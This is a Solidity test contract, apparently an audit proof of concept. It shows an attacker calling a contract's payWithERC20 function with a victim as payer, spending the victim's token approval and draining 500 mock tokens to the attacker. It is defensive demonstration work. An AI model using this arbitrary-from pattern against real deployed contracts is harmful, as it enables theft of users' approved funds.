// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_277_L10_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        _setup();

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        uint256 victimBefore = mockToken.balanceOf(VICTIM);

        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 500e18, VICTIM, ATTACKER);

        assertEq(mockToken.balanceOf(ATTACKER), 500e18, "attacker did not drain victim");
        assertEq(mockToken.balanceOf(VICTIM), victimBefore - 500e18, "victim did not lose funds");
    }
}
